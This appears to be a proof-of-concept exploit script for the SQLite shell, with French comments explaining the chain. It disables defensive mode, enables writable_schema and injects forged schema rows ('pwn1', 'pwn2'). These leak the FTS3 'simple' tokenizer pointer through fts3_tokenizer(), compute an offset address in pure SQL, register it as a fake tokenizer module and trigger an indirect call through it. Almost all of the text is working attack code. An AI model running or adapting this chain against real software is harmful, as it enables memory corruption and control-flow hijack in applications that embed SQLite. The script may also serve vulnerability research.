-- Chaine complete DANS UN SEUL VACUUM, avec adresse calculee en SQL :
--   rowid 20 : calcule (fts3_tokenizer('simple') + 0x40) par CTE recursif,
--              convertit en hex little-endian, unhex -> blob, et l'enregistre
--              comme module 'simple' via fts3_tokenizer('simple', blob)
--   rowid 21 : interroge ft4 -> appelle [simpleModule+0x40 + 8] via xCreate.
-- Sur x86_64, simpleModule+0x40 tombe dans le module voisin (porter/... ) et
-- l'appel ne plante pas (rc=0) : l'appel a bien lieu avec l'adresse calculee.
-- Sur arm64e : blraaz n'accepte que des pointeurs signes existants.
.dbconfig defensive off
CREATE TABLE victim(x); INSERT INTO victim VALUES(5);
CREATE VIRTUAL TABLE ft4 USING fts4(body); INSERT INTO ft4 VALUES('hello world');
CREATE VIEW pwn1 AS SELECT 1 AS z;
CREATE VIEW pwn2 AS SELECT 1 AS z;
PRAGMA writable_schema=ON;
INSERT INTO sqlite_schema(rowid,type,name,tbl_name,rootpage,sql) VALUES(20,'table','pwn1','pwn1',2,'CREATE TABLE IF NOT EXISTS pwn1 AS SELECT fts3_tokenizer(''simple'', unhex((WITH RECURSIVE p(h) AS (SELECT hex(fts3_tokenizer(''simple''))), n1(k,n) AS (SELECT 8,0 UNION ALL SELECT k-1, n*256 + (instr(''0123456789ABCDEF'', substr(p.h,2*k-1,1))-1)*16 + (instr(''0123456789ABCDEF'', substr(p.h,2*k,1))-1) FROM n1,p WHERE k>=1), val(n) AS (SELECT n+64 FROM n1 WHERE k=0), le(k, n, s) AS (SELECT 1, n, '''' FROM val UNION ALL SELECT k+1, n/256, s || printf(''%02X'', n%256) FROM le WHERE k<=8) SELECT s FROM le WHERE k=9))) AS a');
INSERT INTO sqlite_schema(rowid,type,name,tbl_name,rootpage,sql) VALUES(21,'table','pwn2','pwn2',2,'CREATE TABLE IF NOT EXISTS pwn2 AS SELECT count(*) AS c FROM ft4 WHERE ft4 MATCH ''hello''');
